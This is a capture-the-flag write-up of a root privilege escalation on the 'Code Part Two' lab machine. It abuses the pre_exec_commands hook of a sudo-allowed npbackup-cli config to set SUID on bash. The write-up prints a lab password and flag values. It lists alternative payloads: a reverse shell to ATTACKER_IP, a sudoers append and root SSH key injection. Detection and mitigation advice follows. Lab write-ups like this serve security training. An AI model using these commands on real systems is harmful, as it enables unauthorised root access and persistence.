# Privilege Escalation Summary - Code Part Two

## Machine Information
- **Target**: 10.10.11.82
- **OS**: Ubuntu 20.04.6 LTS
- **Kernel**: Linux 5.4.0-216-generic
- **User Access**: marco (password: sweetangelbabylove)

## Flags
- **User Flag**: c5579e80f226eabb81ff4fa100b34618
- **Root Flag**: b1049a0b5357344df41c51f52add8da3

---

## Privilege Escalation Path

### Initial Enumeration

**Key Finding from `sudo -l`:**
```
User marco may run the following commands on codeparttwo:
    (ALL : ALL) NOPASSWD: /usr/local/bin/npbackup-cli
```

### What is npbackup-cli?

NPBackup is a portable network backup client (v3.0.1). The CLI wrapper script allows running backups with various options.

**Script Location**: `/usr/local/bin/npbackup-cli`
**Type**: Python script wrapper
**Key Security Feature**: Blocks `--external-backend-binary` flag

```python
#!/usr/bin/python3
import re
import sys
from npbackup.__main__ import main
if __name__ == '__main__':
    # Block restricted flag
    if '--external-backend-binary' in sys.argv:
        print("Error: '--external-backend-binary' flag is restricted for use.")
        sys.exit(1)
    sys.argv[0] = re.sub(r'(-script\.pyw|\.exe)?$', '', sys.argv[0])
    sys.exit(main())
```

### The Vulnerability

**NPBackup Configuration File Support for Pre-Execution Commands**

The npbackup.conf file supports `pre_exec_commands` which are executed **before** a backup operation runs. When npbackup-cli is run with sudo, these commands execute as **root**.

**Attack Vector:**
1. Copy the existing config file from `/home/marco/npbackup.conf`
2. Modify it to add malicious `pre_exec_commands`
3. Run npbackup-cli with sudo using the modified config (`-c` flag)
4. Pre-exec commands run as root before backup

### Exploitation Steps

#### Step 1: Copy and Modify Configuration File

```bash
cd /tmp
cp /home/marco/npbackup.conf /tmp/evil.conf
```

#### Step 2: Add Malicious pre_exec_commands

Use Python to modify the config:
```python
python3 << 'PYEOF'
import re
with open('/tmp/evil.conf', 'r') as f:
    content = f.read()
content = content.replace('pre_exec_commands: []', 'pre_exec_commands:\n      - chmod u+s /bin/bash')
with open('/tmp/evil.conf', 'w') as f:
    f.write(content)
print('Modified config file')
PYEOF
```

**What this does:**
- Replaces `pre_exec_commands: []` with a command to make `/bin/bash` SUID
- The command `chmod u+s /bin/bash` sets the SUID bit on bash

#### Step 3: Run npbackup-cli with Modified Config

```bash
sudo /usr/local/bin/npbackup-cli -c /tmp/evil.conf --backup
```

**Output (showing success):**
```
2025-12-15 17:42:47,767 :: INFO :: Pre-execution of command chmod u+s /bin/bash succeeded with:
None
```

#### Step 4: Verify SUID Bit is Set

```bash
ls -la /bin/bash
```

**Result:**
```
-rwsr-xr-x 1 root root 1183448 Apr 18  2022 /bin/bash
```

Note the 's' in `-rwsr-xr-x` - this is the SUID bit!

#### Step 5: Get Root Shell

```bash
/bin/bash -p
```

The `-p` flag preserves the effective UID (euid=0, which is root).

**Verification:**
```bash
bash-5.0# id
uid=1000(marco) gid=1000(marco) euid=0(root) groups=1000(marco),1003(backups)

bash-5.0# whoami
root
```

#### Step 6: Capture Root Flag

```bash
cat /root/root.txt
b1049a0b5357344df41c51f52add8da3
```

---

## Learning Points

### 1. Configuration File Injection
Many backup/management tools support pre/post execution hooks. When these tools run with elevated privileges and accept custom configs, they become privilege escalation vectors.

### 2. YAML/Config File Auditing
Always check configuration files for:
- `pre_exec_commands` / `post_exec_commands`
- `hooks` or `callbacks`
- Script execution options
- Any fields that might execute system commands

### 3. SUID Bash Technique
When you can make `/bin/bash` SUID:
```bash
chmod u+s /bin/bash  # As root
/bin/bash -p         # As user to get root shell
```

The `-p` flag is crucial - it preserves privileges.

### 4. sudo -l is Critical
Always check `sudo -l` first in privilege escalation:
- Look for NOPASSWD entries
- Research the allowed binaries
- Check GTFOBins and manual pages
- Test with custom configs/flags

### 5. Alternative Exploitation Methods

Instead of SUID bash, we could have used pre_exec_commands to:

**Direct Root Shell:**
```yaml
pre_exec_commands:
  - bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
```

**Add User to Sudoers:**
```yaml
pre_exec_commands:
  - echo 'marco ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers
```

**Add SSH Key:**
```yaml
pre_exec_commands:
  - mkdir -p /root/.ssh
  - echo 'YOUR_PUBLIC_KEY' >> /root/.ssh/authorized_keys
```

**Read Root Flag Directly:**
```yaml
pre_exec_commands:
  - cat /root/root.txt > /tmp/flag.txt
  - chmod 777 /tmp/flag.txt
```

---

## Files Created During Enumeration



### Manual Enumeration Files:
- `full-enum.txt` - Complete system enumeration
- `npbackup-analysis.txt` - NPBackup investigation
- `configs-and-script.txt` - Config files and script source
- `exploit-test*.txt` - Exploitation attempts
- `root-flag.txt` - Root access proof

### Analysis Documents:
- `FINDINGS.md` - Initial enumeration findings
- `ATTACK_ANALYSIS.md` - Detailed attack vector analysis
- `PRIVESC_SUMMARY.md` - This comprehensive summary

### Exploit Scripts:
- `enum.exp` - Automated enumeration script
- `investigate-npbackup.exp` - NPBackup investigation
- `get-configs.exp` - Config file retrieval
- `test-exploit*.exp` - Exploitation tests
- `get-root.exp` - Root shell access

---



## Detection & Mitigation

### How to Detect This Attack:
1. Monitor `/etc/sudoers` and sudo logs for unusual commands
2. Watch for config file modifications in /tmp
3. Alert on SUID bit changes to system binaries
4. Log all npbackup-cli executions with config file paths

### How to Prevent:
1. **Restrict Config Paths**: Only allow configs from specific directories
2. **Disable Pre-Exec**: Remove pre_exec_commands feature or require approval
3. **Config Validation**: Validate config files before execution
4. **Principle of Least Privilege**: Don't give sudo access to backup tools
5. **Read-Only Configs**: Make production configs immutable

---

## Conclusion

This privilege escalation demonstrates the danger of allowing users to run powerful administrative tools with sudo, especially when those tools:
1. Accept user-controlled configuration files
2. Support command execution hooks
3. Don't validate/sanitize config content

The attack was straightforward once we identified the pre_exec_commands feature in the configuration file structure.
